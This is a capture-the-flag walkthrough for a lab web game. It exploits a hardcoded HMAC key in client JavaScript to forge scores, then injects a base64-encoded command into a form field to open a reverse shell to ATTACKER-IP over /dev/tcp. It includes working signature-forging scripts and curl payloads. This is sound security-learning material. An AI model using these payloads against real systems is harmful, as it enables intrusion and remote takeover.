


Found some ineteresting ports after doing nmap.

```text
$ nmap -sVC 10.49.154.166 
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-22 20:52 +0530
Nmap scan report for 10.49.154.166
Host is up (0.12s latency).
Not shown: 998 closed tcp ports (reset)
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 c2:4b:14:fe:b4:0b:f2:fb:0c:3b:cb:06:13:42:3d:0a (ECDSA)
|_  256 53:a5:cf:c7:39:f3:21:d1:fc:92:09:c4:6c:c7:36:c2 (ED25519)
31337/tcp open  http    Werkzeug httpd 3.1.9 (Python 3.12.3)
|_http-server-header: Werkzeug/3.1.9 Python/3.12.3
|_http-title: Cypher Creek Ransom Portal
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.70 seconds

```
Opened the 31337 port in browser found a game of yeti.
<img width="1920" height="839" alt="game-in-browser" src="https://github.com/user-attachments/assets/43804951-cb7b-45cd-b520-f8eb0d486af0" />

I viewed the Page source and saw two interesting JS files at the bottom , one named `sha256.js` and `game.js`, clicked both and got a vulnerability.

This is client-side trust / CWE-602 + CWE-321 (hardcoded cryptographic key):
1. The HMAC signing key SCORE_SECRET = "yeti-loves-round-numbers" is shipped in game.js, in plaintext, to every visitor.
2. The score is computed and signed on the client. The server never plays the game; it only checks HMAC(secret, score) == sig.

<img width="1920" height="840" alt="main.js-code" src="https://github.com/user-attachments/assets/5f39fd6b-93bf-414a-852d-123b45d9547e" />

Now I used burp to see how actually these signatures look.

I played the game and intercepted the request, for each score it's storing a different signature value and posting in `/api/score`.

<img width="1920" height="796" alt="test1-pic" src="https://github.com/user-attachments/assets/0a07b916-c9e2-4008-b873-1a6910464beb" />

The above image was for score=0 , next i played well and had a score=2. Here I got a different `sig` value.

```http
{"score":2,"sig":"b2b03d376a86a1bcd8bdc46a910878b14d8b885ff36e8d45092ab70a067d0575"}
```

Made a small python code which actually trggers these signatures by the string `yeti-loves-round-numbers` , this type of code was already present in ther JS code but I tested with more higher scores.

```py
python3 - <<'EOF'
import hmac, hashlib
secret = b"yeti-loves-round-numbers"
for s in [2, 10, 50, 100, 1337, 9999]:
    print(s, hmac.new(secret, str(s).encode(), hashlib.sha256).hexdigest())
EOF
```

These generates the signatures which the game actually makes .

<img width="1029" height="314" alt="forging-signature" src="https://github.com/user-attachments/assets/7bdc447c-f1a6-4da5-9fdf-0f8163097fbd" />

Now I tried to see with the more higher scores what message does it gives.

```bash
TARGET=http://target-ip:31337

for S in 5 10 25 50 100 500 1000 10000; do
  SIG=$(python3 -c "import hmac,hashlib;print(hmac.new(b'yeti-loves-round-numbers',b'$S',hashlib.sha256).hexdigest())")
  echo "== score=$S"
  curl -s -X POST "$TARGET/api/score" \
    -H 'Content-Type: application/json' \
    -d "{\"score\":$S,\"sig\":\"$SIG\"}"
  echo
done
```

<img width="1587" height="777" alt="win-threshold" src="https://github.com/user-attachments/assets/b37910f8-e8ef-4af3-91f7-b5a5b67bbcfd" />

So the threshold is 50 , after that its's giving a different message which confirms the vulnerability.

---

Now I used `ffuf` to see if any other directories present, and found a dir.

```text
$ ffuf -u "$TARGET/FUZZ" -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403  

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://10.49.154.166:31337/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/dirb/common.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,301,302,403
________________________________________________

                        [Status: 200, Size: 1654, Words: 271, Lines: 51, Duration: 109ms]
vault                   [Status: 302, Size: 189, Words: 18, Lines: 6, Duration: 110ms]
:: Progress: [4614/4614] :: Job [1/1] :: 159 req/sec :: Duration: [0:00:34] :: Errors: 0 ::
```

Now I thought of getting the cookie frombrowser but can't find in the Dev tools. So for this I made a bash code to retrieve the session and from there we'll get our first flag.

```bash
TARGET=http://target-ip:31337
SIG=$(python3 -c "import hmac,hashlib;print(hmac.new(b'yeti-loves-round-numbers',b'50',hashlib.sha256).hexdigest())")

curl -si -c cookies.txt -X POST "$TARGET/api/score" \
  -H 'Content-Type: application/json' \
  -d "{\"score\":50,\"sig\":\"$SIG\"}"

curl -s -b cookies.txt "$TARGET/vault" | tee vault.html
```

After running it , it'll send the cookie on score 50 as we got a suspicious message in this score. And yes , we got the first flag.

<img width="1920" height="843" alt="first-flag" src="https://github.com/user-attachments/assets/755a23fb-6999-41c3-ad4f-5082ea2e8eec" />

---

Then after many tries found a way to get our second flag.  
I tried LFI, and tried to see if any sus enpoint available,SQLi ,all didn't work.

While testing I saw we can get a RCE through our session cookie.

```bash
TARGET=http://target-ip:31337
SESS='session=PASTE-YOUR-SESSION-COOKIE'

run() {
  local b
  b=$(printf '%s' "$1" | base64 -w0)
  curl -s -b "$SESS" -X POST "$TARGET/api/recover" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode "household=creekside_inn; echo $b | base64 -d | bash"
  echo
}

run 'bash -c "bash -i >& /dev/tcp/ATTACKER-IP/4444 0>&1"'
```

Before running this code ,open another terminal and start netcat listener on port 4444, to grab the shell. Then run the above code and you'll get the shell.

<img width="1451" height="455" alt="second-flag" src="https://github.com/user-attachments/assets/6f9843bb-ab13-4e6d-a047-3c858e7dd454" />

From here we'll get our second flag.



